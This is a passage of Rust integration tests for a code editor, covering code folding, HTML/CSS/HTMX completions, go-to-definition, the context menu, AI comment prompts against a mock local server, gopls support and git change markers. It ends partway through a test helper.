    let path = h.dir.join("fold.go");
    h.ws().editor.open(&path);
    h.frame(vec![]);
    assert_eq!(h.folded(), [2], "restored");
    h.menu(Cmd::FoldAll);
    assert_eq!(h.folded(), [2, 7]);
    h.menu(Cmd::UnfoldAll);
    assert!(h.folded().is_empty());
    h.frame(vec![]);
    let saved = fs::read_to_string(h.dir.join(".acky/cache/folds.toml")).unwrap();
    assert!(
        !saved.contains("fold.go"),
        "nothing folded, nothing kept: {saved}"
    );
}

#[test]
fn clicking_the_chevron_or_placeholder_toggles_a_fold() {
    let mut h = fold_project("fold-click");
    let (run, cw) = h.text_run("func main").expect("header row");
    // The fold lane is just left of the text (see editor::view::Gutter).
    let lane = egui::pos2(
        (run.x0 - 1.85 * cw) as f32,
        ((run.y0 + run.y1) / 2.0) as f32,
    );
    let click = |h: &mut Harness, pos| {
        for pressed in [true, false] {
            h.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        h.frame(vec![]);
    };
    click(&mut h, lane);
    assert_eq!(h.folded(), [2], "chevron folds");
    // The `…` placeholder sits half a cell after the header's text.
    let (run, cw) = h.text_run("func main").unwrap();
    let pill = egui::pos2((run.x1 + 2.0 * cw) as f32, ((run.y0 + run.y1) / 2.0) as f32);
    click(&mut h, pill);
    assert!(h.folded().is_empty(), "placeholder unfolds");
}

#[test]
fn find_unfolds_a_fold_hiding_its_match() {
    let mut h = fold_project("fold-find");
    h.menu(Cmd::FoldAll);
    assert_eq!(h.folded(), [2, 7]);
    h.menu(Cmd::Find);
    h.frame(vec![]);
    h.type_text("needle");
    h.frame(vec![]);
    assert_eq!(h.folded(), [2], "the fold around the match opened");
    assert!(h.text_run("\tneedle()").is_some());
}

// ---- Go, HTML and HTMX (#13) ------------------------------------------------

const SITE_CSS: &str = ".btn {}\n.btn-primary {}\n";
const MAIN_GO: &str = "package main\n\nimport \"net/http\"\n\nfunc main() {\n\thttp.HandleFunc(\"/orders\", orders)\n}\n\nfunc orders(w http.ResponseWriter, r *http.Request) {}\n";
const CARD: &str = "{{define \"card\"}}<div class=\"card\"></div>{{end}}\n";
const INDEX: &str =
    "<button class=\"wide bt\" hx-get=\"/\">Orders</button>\n{{template \"ca\" .}}\n";

fn site(name: &str) -> Harness {
    let mut h = Harness::with_files(
        name,
        &[
            ("site.css", SITE_CSS),
            ("main.go", MAIN_GO),
            ("card.gohtml", CARD),
            ("index.gohtml", INDEX),
        ],
    );
    h.wait_for_index(|i| {
        i.find(crate::index::Kind::Route, "/orders").is_some()
            && i.find(crate::index::Kind::Template, "card").is_some()
    });
    let path = h.dir.join("index.gohtml");
    h.ws().editor.open(&path);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.frame(vec![]);
    h
}

impl Harness {
    fn wait_for_index(&mut self, ready: impl Fn(&crate::index::Index) -> bool) {
        let start = std::time::Instant::now();
        loop {
            self.frame(vec![]);
            if self.ws().index.shared.read().is_ok_and(|i| ready(&i)) {
                return;
            }
            assert!(
                start.elapsed() < std::time::Duration::from_secs(5),
                "index didn't get there"
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
    }

    /// Put the caret right after the first `needle` in the active tab.
    fn caret_after(&mut self, needle: &str) {
        let text = self.doc_text();
        let byte = text.find(needle).unwrap() + needle.len();
        let at = text[..byte].chars().count();
        let id = self.ws().editor.active_doc().unwrap().id;
        self.ws()
            .editor
            .doc_mut(id)
            .unwrap()
            .select_and_show(at..at);
        self.frame(vec![]);
    }

    fn popup_items(&mut self) -> Vec<String> {
        self.ws().editor.active_doc().unwrap().completion_items()
    }

    /// ⌘-click the character `col` chars into the text run starting with
    /// `prefix`.
    fn command_click(&mut self, prefix: &str, col: usize) {
        let (run, cw) = self.text_run(prefix).expect("row on screen");
        let pos = egui::pos2(
            (run.x0 + (col as f64 + 0.3) * cw) as f32,
            ((run.y0 + run.y1) / 2.0) as f32,
        );
        // egui reads held modifiers from ModifiersChanged, like the OS sends.
        self.frame(vec![Event::ModifiersChanged(Modifiers::COMMAND)]);
        for pressed in [true, false] {
            self.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: Modifiers::COMMAND,
                },
            ]);
        }
        self.frame(vec![Event::ModifiersChanged(Modifiers::NONE)]);
        self.frame(vec![]);
    }

    /// Right-click the character `col` chars into the text run starting
    /// with `prefix`.
    fn right_click(&mut self, prefix: &str, col: usize) {
        let (run, cw) = self.text_run(prefix).expect("row on screen");
        let pos = egui::pos2(
            (run.x0 + (col as f64 + 0.3) * cw) as f32,
            ((run.y0 + run.y1) / 2.0) as f32,
        );
        for pressed in [true, false] {
            self.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Secondary,
                    pressed,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        self.frame(vec![]);
    }

    fn active_file(&mut self) -> (String, usize) {
        let dir = self.dir.clone();
        let doc = self.ws().editor.active_doc().unwrap();
        let name = doc
            .path
            .as_ref()
            .unwrap()
            .strip_prefix(&dir)
            .unwrap()
            .to_string_lossy()
            .into_owned();
        (name, doc.cursor.0)
    }
}

#[test]
fn html_completions_come_from_css_routes_and_templates() {
    let mut h = site("idx-complete");
    // class="wide bt|"
    h.caret_after("wide bt");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert_eq!(h.popup_items(), ["btn", "btn-primary"]);
    h.key_with(Key::ArrowDown, Modifiers::NONE);
    h.key_with(Key::Enter, Modifiers::NONE);
    assert!(
        h.doc_text()
            .starts_with("<button class=\"wide btn-primary\" hx-get=\"/\">"),
        "{}",
        h.doc_text()
    );
    // hx-get="/|"
    h.caret_after("hx-get=\"/");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert_eq!(h.popup_items(), ["/orders"]);
    h.key_with(Key::Enter, Modifiers::NONE);
    assert!(h.doc_text().contains("hx-get=\"/orders\">Orders"));
    // {{template "ca|" .}}
    h.caret_after("{{template \"ca");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert_eq!(h.popup_items(), ["card", "card.gohtml"]);
    h.key_with(Key::Enter, Modifiers::NONE);
    assert!(h.doc_text().contains("{{template \"card\" .}}"));
    // Typing opens the list by itself.
    h.caret_after("class=\"");
    h.type_text("b");
    assert_eq!(h.popup_items(), ["btn", "btn-primary"]);
    h.key_with(Key::Escape, Modifiers::NONE);

    // The opening quote is enough (#44): every class, straight away.
    h.caret_after("Orders</button>");
    h.type_text(" <i class=");
    assert!(h.popup_items().is_empty());
    h.type_text("\"");
    assert_eq!(h.popup_items(), ["btn", "btn-primary"]);
    // A closing quote, or a quote in plain text, opens nothing.
    h.type_text("btn\"");
    assert!(h.popup_items().is_empty(), "{:?}", h.popup_items());
    h.type_text("> it's");
    assert!(h.popup_items().is_empty(), "{:?}", h.popup_items());
}

#[test]
fn command_click_jumps_to_classes_routes_and_templates() {
    let mut h = Harness::with_files(
        "idx-define",
        &[
            ("site.css", SITE_CSS),
            ("main.go", MAIN_GO),
            ("card.gohtml", CARD),
            (
                "index.gohtml",
                "<b class=\"btn-primary\" hx-get=\"/orders\">x</b>\n{{template \"card\" .}}\n",
            ),
        ],
    );
    h.wait_for_index(|i| i.find(crate::index::Kind::Template, "card").is_some());
    let index = h.dir.join("index.gohtml");
    for (col, want) in [(12, ("site.css", 2)), (32, ("main.go", 6))] {
        h.ws().editor.open(&index);
        h.frame(vec![]);
        h.command_click("<b class", col);
        assert_eq!(h.active_file(), (want.0.to_owned(), want.1));
    }
    h.ws().editor.open(&index);
    h.frame(vec![]);
    h.command_click("{{template", 12);
    assert_eq!(h.active_file(), ("card.gohtml".to_owned(), 1));
}

#[test]
fn command_i_goes_to_the_definition() {
    let mut h = Harness::with_files(
        "idx-cmd-i",
        &[
            ("site.css", SITE_CSS),
            ("index.gohtml", "<b class=\"btn-primary\">x</b>\n"),
        ],
    );
    h.wait_for_index(|i| {
        i.find(crate::index::Kind::CssClass, "btn-primary")
            .is_some()
    });
    let file = h.dir.join("index.gohtml");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.caret_after("btn-pri");
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.press(Key::I, Modifiers::COMMAND);
    h.frame(vec![]);
    assert_eq!(h.active_file(), ("site.css".to_owned(), 2));
}

#[test]
fn right_click_definition_jumps_like_command_click() {
    let mut h = Harness::with_files(
        "idx-menu-define",
        &[
            ("site.css", SITE_CSS),
            ("index.gohtml", "<b class=\"btn-primary\">x</b>\n"),
        ],
    );
    h.wait_for_index(|i| {
        i.find(crate::index::Kind::CssClass, "btn-primary")
            .is_some()
    });
    let file = h.dir.join("index.gohtml");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("<b class", 12);
    h.click("Go To");
    h.click("Definition");
    h.frame(vec![]);
    h.frame(vec![]);
    assert_eq!(h.active_file(), ("site.css".to_owned(), 2));
}

const COMMENT_ME: &str = "package main\n\nfunc Add(a, b int) int {\n\treturn a + b\n}\n";

fn ai_settings(h: &mut Harness, endpoint: &str) {
    let s = &mut h.app.settings.suggestions;
    s.enabled = true;
    s.automatic = false;
    s.endpoint = endpoint.to_owned();
    s.api_key = "fixture-key".into();
    s.model = "fixture-model".into();
}

#[test]
fn select_function_selects_and_copies_the_function() {
    let mut h = Harness::with_files("menu-select-func", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("Select Function");
    h.frame(vec![]);
    let func = "func Add(a, b int) int {\n\treturn a + b\n}";
    assert_eq!(h.ws().editor.active_doc().unwrap().selected_text(), func);
    assert_eq!(h.copied.last().map(String::as_str), Some(func));
    // Outside a function it's greyed out.
    h.press(Key::Escape, Modifiers::NONE);
    h.right_click("package", 3);
    let id = h.button("Select Function").expect("in the menu");
    assert!(h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
}

#[test]
fn ai_comments_is_greyed_out_without_code_suggestions() {
    let mut h = Harness::with_files("menu-ai-off", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    let id = h.button("AI Comments").expect("in the menu");
    assert!(h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
}

#[test]
fn ai_comments_adds_comments_to_the_function_as_one_undo_step() {
    let answer = "// Add returns the sum of a and b.\nfunc Add(a, b int) int {\n\t// Plain addition.\n\treturn a + b\n}";
    let (endpoint, wire, server) = crate::suggestions::tests::mock_reply(answer);
    let mut h = Harness::with_files("menu-ai-on", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, &endpoint);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("AI Comments");
    h.until("the comments", |h| {
        h.doc_text().contains("// Plain addition.")
    });
    assert_eq!(h.doc_text(), format!("package main\n\n{answer}\n"));
    let sent = wire.recv().unwrap();
    let user = sent["messages"][1]["content"].as_str().unwrap();
    assert!(user.contains("func Add(a, b int) int"), "{user}");
    assert!(!user.contains("package main"), "only the function: {user}");
    server.join().unwrap();
    h.menu(Cmd::Undo);
    assert_eq!(h.doc_text(), COMMENT_ME);
}

#[test]
fn a_green_spinner_shows_while_ai_comments_are_written() {
    let answer = "// Add adds.\nfunc Add(a, b int) int {\n\treturn a + b\n}";
    let (endpoint, _wire, server) =
        crate::suggestions::tests::mock_reply_after(std::time::Duration::from_millis(600), answer);
    let mut h = Harness::with_files("menu-ai-spinner", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, &endpoint);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    assert!(!h.has_label_text("AI Comments: writing…"));
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("AI Comments");
    h.frame(vec![]);
    assert!(
        h.has_label_text("AI Comments: writing…"),
        "the spinner while it works"
    );
    h.until("the comments", |h| h.doc_text().contains("// Add adds."));
    h.frame(vec![]);
    assert!(!h.has_label_text("AI Comments: writing…"), "gone when done");
    server.join().unwrap();
}

#[test]
fn ai_comments_that_change_the_code_are_refused() {
    let answer = "// Add adds.\nfunc Add(a, b int) int {\n\treturn b + a\n}";
    let (endpoint, _wire, server) = crate::suggestions::tests::mock_reply(answer);
    let mut h = Harness::with_files("menu-ai-bad", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, &endpoint);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("AI Comments");
    h.until("the refusal", |h| {
        h.ws().notices.said.iter().any(|t| t.title == "AI Comments")
    });
    server.join().unwrap();
    assert_eq!(h.doc_text(), COMMENT_ME);
}

/// A prompt that works on `works_on` and shows its answer in the panel.
fn explain(works_on: crate::ai_prompts::WorksOn) -> crate::ai_prompts::Prompt {
    crate::ai_prompts::Prompt {
        title: "Explain".into(),
        description: "Says what it does".into(),
        prompt: "Explain this.".into(),
        works_on,
        ..Default::default()
    }
}

#[test]
fn the_ai_menu_lists_prompts_in_order() {
    let mut h = Harness::with_files("menu-ai-list", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, "http://127.0.0.1:9/v1");
    h.app.settings.ai.prompts = vec![
        crate::ai_prompts::ai_comments(),
        explain(crate::ai_prompts::WorksOn::Selection),
    ];
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    let y = |h: &Harness, label: &str| {
        let id = h
            .button(label)
            .unwrap_or_else(|| panic!("{label} in the menu"));
        h.nodes
            .iter()
            .find(|(i, _)| *i == id)
            .unwrap()
            .1
            .bounds()
            .unwrap()
            .y0
    };
    let (a, b, c) = (
        y(&h, "AI Comments"),
        y(&h, "Explain"),
        y(&h, "Edit AI Prompts…"),
    );
    assert!(a < b && b < c, "{a} {b} {c}");
}

#[test]
fn a_selection_prompt_is_greyed_without_a_selection() {
    let mut h = Harness::with_files("menu-ai-sel", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, "http://127.0.0.1:9/v1");
    h.app.settings.ai.prompts = vec![explain(crate::ai_prompts::WorksOn::Selection)];
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    let id = h.button("Explain").expect("in the menu");
    assert!(h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
    h.key(Key::Escape);
    h.menu(Cmd::SelectAll);
    h.right_click("\treturn", 3);
    h.click("AI");
    let id = h.button("Explain").expect("in the menu");
    assert!(h.nodes.iter().any(|(i, n)| *i == id && !n.is_disabled()));
}

#[test]
fn with_no_prompts_the_ai_menu_still_offers_edit() {
    let mut h = Harness::with_files("menu-ai-none", &[("add.go", COMMENT_ME)]);
    h.app.settings.ai.prompts.clear();
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("Edit AI Prompts…");
    h.frame(vec![]);
    assert!(h.app.settings_ui.open);
    assert_eq!(h.app.settings_ui.pane(), settings_window::Pane::AiPrompts);
}

#[test]
fn the_spinner_names_the_running_prompt() {
    let (endpoint, _wire, server) = crate::suggestions::tests::mock_reply_after(
        std::time::Duration::from_millis(600),
        "It adds.",
    );
    let mut h = Harness::with_files("menu-ai-name", &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, &endpoint);
    h.app.settings.ai.prompts = vec![explain(crate::ai_prompts::WorksOn::Function)];
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("Explain");
    h.frame(vec![]);
    assert!(h.has_label_text("Explain: writing…"));
    h.until("done", |h| !h.has_label_text("Explain: writing…"));
    server.join().unwrap();
}

#[test]
fn right_click_anywhere_opens_the_menu() {
    let mut h = Harness::with_files(
        "menu-blank",
        &[("notes.go", "package main\n\n\nfunc a() {}\n")],
    );
    let file = h.dir.join("notes.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("func a", 5);
    h.click("Go To");
    let id = h.button("Definition").expect("on a word");
    assert!(!h.is_disabled(id));
    h.press(Key::Escape, Modifiers::NONE);
    h.press(Key::Escape, Modifiers::NONE);
    // Past the end of a line: the menu still opens, Definition greyed.
    h.right_click("package", 20);
    assert!(
        h.has_button("Paste"),
        "the menu opens past the end of a line"
    );
    h.click("Go To");
    let id = h.button("Definition").expect("in Go To");
    assert!(h.is_disabled(id));
}

#[test]
fn the_menu_reads_bookmark_todo_cut_copy_paste_go_to_ai() {
    let mut h = Harness::with_files("menu-order", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    let order = [
        "Add Bookmark",
        "Add TODO",
        "Cut",
        "Copy",
        "Paste",
        "Go To",
        "AI",
        "Select Function",
    ];
    let ys: Vec<f64> = order.iter().map(|l| h.button_y(l)).collect();
    assert!(ys.windows(2).all(|w| w[0] < w[1]), "{order:?} {ys:?}");
}

#[test]
fn cut_and_copy_are_greyed_with_nothing_selected() {
    let mut h = Harness::with_files("menu-copy", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    for label in ["Cut", "Copy"] {
        let id = h.button(label).unwrap();
        assert!(h.is_disabled(id), "{label} with nothing selected");
    }
    let id = h.button("Paste").unwrap();
    assert!(!h.is_disabled(id));
}

#[test]
fn copy_and_cut_from_the_menu_use_the_selection() {
    let mut h = Harness::with_files("menu-cut", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.caret_after("\treturn ");
    h.key_with(Key::End, Modifiers::SHIFT);
    // Right-clicking inside the selection keeps it (a tab is 4 columns).
    h.right_click("\treturn", 13);
    h.click("Copy");
    assert_eq!(h.copied.last().map(String::as_str), Some("a + b"));
    h.right_click("\treturn", 13);
    h.click("Cut");
    assert_eq!(h.doc_text(), COMMENT_ME.replace("return a + b", "return "));
}

#[test]
fn paste_from_the_menu_puts_the_clipboard_at_the_click() {
    let mut h = Harness::with_files("menu-paste", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    crate::app::set_test_clipboard("b * ");
    // Before the last b (a tab is 4 columns).
    h.right_click("\treturn", 15);
    h.click("Paste");
    assert_eq!(h.doc_text(), COMMENT_ME.replace("a + b", "a + b * b"));
}

#[test]
fn add_bookmark_writes_a_comment_above_the_line() {
    let mut h = Harness::with_files("menu-bookmark", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("Add Bookmark");
    h.type_text("the sum");
    assert_eq!(
        h.doc_text(),
        COMMENT_ME.replace("\treturn", "\t// BOOKMARK: the sum\n\treturn")
    );
}

#[test]
fn add_todo_in_a_template_uses_its_comments() {
    let mut h = Harness::with_files(
        "menu-todo",
        &[("card.gohtml", "<div>\n  {{.Name}}\n</div>\n")],
    );
    let file = h.dir.join("card.gohtml");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("  {{.Name", 4);
    h.click("Add TODO");
    h.type_text("escape it");
    let text = h.doc_text();
    assert_eq!(
        text,
        "<div>\n  {{/* TODO: escape it */}}\n  {{.Name}}\n</div>\n"
    );
    let found = crate::bookmarks::scan_text(&file, &text);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].name, "escape it");
}

#[test]
fn go_to_lists_the_structure_and_jumps_there() {
    let text = "package main\n\nfunc Add(a, b int) int {\n\treturn a + b\n}\n\nfunc Sub(a, b int) int {\n\treturn a - b\n}\n";
    let mut h = Harness::with_files("menu-goto", &[("calc.go", text)]);
    let file = h.dir.join("calc.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("package", 3);
    h.click("Go To");
    assert!(h.has_button("Add"));
    h.click("Sub");
    h.frame(vec![]);
    let doc = h.ws().editor.active_doc().unwrap();
    assert_eq!(doc.cursor.0, 7, "on func Sub's line");
}
#[test]
fn the_index_drops_stale_results_and_settings_switch_sources_off() {
    let mut h = site("idx-stale");
    // Rename the class, change the route, delete the template file.
    fs::write(h.dir.join("site.css"), ".pill {}\n").unwrap();
    fs::write(
        h.dir.join("main.go"),
        MAIN_GO.replace("/orders", "/invoices"),
    )
    .unwrap();
    fs::remove_file(h.dir.join("card.gohtml")).unwrap();
    h.wait(2.5);
    h.wait_for_index(|i| {
        use crate::index::Kind;
        i.find(Kind::CssClass, "btn").is_none()
            && i.find(Kind::CssClass, "pill").is_some()
            && i.find(Kind::Route, "/orders").is_none()
            && i.find(Kind::Template, "card").is_none()
    });
    h.caret_after("wide bt");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert!(h.popup_items().is_empty(), "no btn any more");
    // Classes off (the editor's plain word list may still answer): HTMX
    // still works.
    h.app.settings.languages.index_css_classes = false;
    h.caret_after("class=\"wide ");
    h.type_text("p");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert!(!h.popup_items().contains(&"pill".to_owned()));
    h.caret_after("hx-get=\"/");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert_eq!(h.popup_items(), ["/invoices"]);
    // HTMX off: classes still work.
    h.app.settings.languages.index_css_classes = true;
    h.app.settings.languages.htmx_completions = false;
    h.caret_after("hx-get=\"/");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert!(!h.popup_items().contains(&"/invoices".to_owned()));
    h.caret_after("class=\"wide p");
    h.key_with(Key::Space, Modifiers::CTRL);
    assert_eq!(h.popup_items(), ["pill"]);
}

#[test]
fn gopls_completes_jumps_and_reports_problems_in_the_app() {
    if crate::lsp::find_gopls("").is_none() {
        return;
    }
    let mut h = Harness::with_files(
        "gopls-app",
        &[
            ("go.mod", "module example.com/t\n\ngo 1.21\n"),
            ("main.go", MAIN_GO),
        ],
    );
    // HTML still works with gopls off (the harness default) …
    assert!(h.ws().gopls.is_none());
    // … and turning it on starts it for the open Go file.
    h.app.settings.languages.use_gopls = true;
    let path = h.dir.join("main.go");
    h.ws().editor.open(&path);
    let wait = |h: &mut Harness, what: &str, f: &dyn Fn(&mut Harness) -> bool| {
        let start = std::time::Instant::now();
        while !f(h) {
            assert!(
                start.elapsed() < std::time::Duration::from_secs(30),
                "gopls: no {what}"
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
            h.frame(vec![]);
        }
    };
    wait(&mut h, "start", &|h| {
        h.ws()
            .gopls
            .as_ref()
            .is_some_and(|g| g.status() == Ok(true))
    });
    // ⌘I on `orders` in HandleFunc goes to its func.
    h.caret_after("\"/orders\", ord");
    h.menu(Cmd::GoToDefinition);
    wait(&mut h, "definition", &|h| h.active_file().1 == 9);
    // Completion after `http.`.
    h.caret_after("func main() {\n");
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.type_text("http.Stat");
    wait(&mut h, "completions", &|h| {
        h.popup_items().iter().any(|i| i == "StatusOK")
    });
    // The half-typed line doesn't compile: Problems and the title bar say so.
    wait(&mut h, "diagnostics", &|h| {
        h.ws()
            .problem_counts()
            .is_some_and(|(errors, _)| errors > 0)
    });
    h.app.handle(&h.ctx.clone(), Action::ShowProblems);
    h.frame(vec![]);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Problems));
    // Off again: gopls stops.
    h.app.settings.languages.use_gopls = false;
    h.frame(vec![]);
    assert!(h.ws().gopls.is_none());
}

#[test]
fn right_click_on_a_func_greys_definition_and_lists_its_usages() {
    if crate::lsp::find_gopls("").is_none() {
        return;
    }
    let mut h = Harness::with_files(
        "gopls-usages",
        &[
            ("go.mod", "module example.com/t\n\ngo 1.21\n"),
            ("main.go", MAIN_GO),
            (
                "other.go",
                "package main\n\nfunc other() {\n\torders(nil, nil)\n}\n",
            ),
        ],
    );
    h.app.settings.languages.use_gopls = true;
    let path = h.dir.join("main.go");
    h.ws().editor.open(&path);
    let wait = |h: &mut Harness, what: &str, f: &dyn Fn(&mut Harness) -> bool| {
        let start = std::time::Instant::now();
        while !f(h) {
            assert!(
                start.elapsed() < std::time::Duration::from_secs(30),
                "gopls: no {what}"
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
            h.frame(vec![]);
        }
    };
    wait(&mut h, "start", &|h| {
        h.ws()
            .gopls
            .as_ref()
            .is_some_and(|g| g.status() == Ok(true))
    });
    let enabled = |h: &Harness, label: &str| {
        let id = h.button(label).expect(label);
        let node = &h.nodes.iter().find(|(i, _)| *i == id).unwrap().1;
        !node.is_disabled()
    };
    // On the func itself: Definition is greyed out.
    h.right_click("func orders", 6);
    h.click("Go To");
    wait(&mut h, "definition check", &|h| {
        h.has_button("Definition") && !enabled(h, "Definition")
    });
    // Usages lists the calls, in both files.
    h.click("Usages");
    wait(&mut h, "usages", &|h| {
        h.has_button("main.go:6") && h.has_button("other.go:4")
    });
    h.click("other.go:4");
    h.frame(vec![]);
    assert_eq!(h.active_file(), ("other.go".to_owned(), 4));
    // On a call: Definition goes to the func.
    h.right_click("\torders(nil", 2);
    h.click("Go To");
    wait(&mut h, "menu on a call", &|h| h.has_button("Definition"));
    assert!(enabled(&h, "Definition"));
    h.click("Definition");
    wait(&mut h, "definition", &|h| {
        h.active_file() == ("main.go".to_owned(), 9)
    });
}

// ---- Git change markers (#16, #25) ------------------------------------------

const COMMITTED: &str = "package main\n\nimport \"fmt\"\n\nfunc main() {\n\tfmt.Println(\"one\")\n\tfmt.Println(\"two\")\n\tfmt.Println(\"three\")\n}\n";

fn repo_project(name: &str) -> Harness {
    let mut h = Harness::with_files(name, &[("main.go", COMMITTED)]);
    let dir = h.dir.clone();
    crate::git::tests::git_isolated(&dir, &["init", "-q", "-b", "main"]);
    crate::git::tests::git_isolated(&dir, &["add", "."]);
    crate::git::tests::git_isolated(&dir, &["commit", "-q", "-m", "first"]);
    // Reopen so the repository is found.
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.ws().editor.open(&dir.join("main.go"));
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h
}

impl Harness {
    fn change_marks(&mut self) -> Vec<(crate::editor::changes::Kind, std::ops::Range<usize>)> {
        self.ws().editor.active_doc().unwrap().change_marks()
    }

    fn wait_for_marks(&mut self, n: usize) {
        let start = std::time::Instant::now();
        while self.change_marks().len() != n {
            assert!(
                start.elapsed() < std::time::Duration::from_secs(10),
                "markers: {:?}",
                self.change_marks()
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
            self.frame(vec![]);
        }
    }

    /// Replace the first `from` in the active tab with `to`, as an edit.
    fn edit(&mut self, from: &str, to: &str) {
        let text = self.doc_text();
        let byte = text.find(from).unwrap();
        let start = text[..byte].chars().count();
        let end = start + from.chars().count();
        let id = self.ws().editor.active_doc().unwrap().id;
        self.ws()
            .editor
            .doc_mut(id)
            .unwrap()
            .replace_ranges(&[(start..end, to.to_owned())], None);
        self.frame(vec![]);
    }
}

#[test]
fn edited_lines_get_change_markers_against_head() {
    use crate::editor::changes::Kind;
    let mut h = repo_project("git-marks");
    h.wait_for_marks(0);
    assert_eq!(h.ws().project.branch.as_deref(), Some("main"));
    h.edit("\"one\"", "\"ONE\""); // line 5 modified
    h.edit("\tfmt.Println(\"three\")\n", ""); // line 7 deleted
    h.edit("import \"fmt\"\n", "import \"fmt\"\nimport \"os\"\n"); // added after line 2
    h.wait_for_marks(3);
    assert_eq!(
        h.change_marks(),
        [
            (Kind::Added, 3..4),
            (Kind::Modified, 6..7),
            (Kind::Deleted, 8..8),
        ]
    );
    // Undo everything: no markers.
    for _ in 0..3 {
        h.shortcut(Key::Z);
    }
    h.wait_for_marks(0);
}

#[test]
fn clicking_a_marker_shows_the_old_text_and_rolls_it_back() {
    let mut h = repo_project("git-rollback");
    h.edit("\"one\"", "\"ONE\"");
    h.edit("\"three\"", "\"THREE\"");
    h.wait_for_marks(2);
    // Click the marker beside the first changed line.
    let (run, cw) = h.text_run("\tfmt.Println(\"ONE\")").expect("row");
    let pos = egui::pos2((run.x0 - 0.8 * cw) as f32, ((run.y0 + run.y1) / 2.0) as f32);
    for pressed in [true, false] {
        h.frame(vec![
            Event::PointerMoved(pos),
            Event::PointerButton {
                pos,
                button: egui::PointerButton::Primary,
                pressed,
                modifiers: Modifiers::NONE,
            },
        ]);
    }
    h.settle();
    h.click_containing("Rollback");
    h.frame(vec![]);
    let text = h.doc_text();
    assert!(text.contains("\"one\""), "first change rolled back");
    assert!(text.contains("\"THREE\""), "the other change stays");
    h.wait_for_marks(1);
    // One ⌘Z brings the change back.
    h.shortcut(Key::Z);
    assert!(h.doc_text().contains("\"ONE\""));
    h.wait_for_marks(2);
}

// ---- branches and the status bar (#14) ---------------------------------------

/// A repository with `a.go` and `b.go` on main, and a `feat/x` branch that
/// changes both.
fn branch_project(name: &str) -> Harness {
    let g = |dir: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(dir, args);
    let mut h = Harness::with_files(
        name,
        &[
            ("a.go", "package a // main\n"),
            ("b.go", "package b // main\n"),
        ],
    );
    let dir = h.dir.clone();
    g(&dir, &["init", "-q", "-b", "main"]);
    g(&dir, &["add", "."]);
    g(&dir, &["commit", "-q", "-m", "first"]);
    g(&dir, &["switch", "-q", "-c", "feat/x"]);
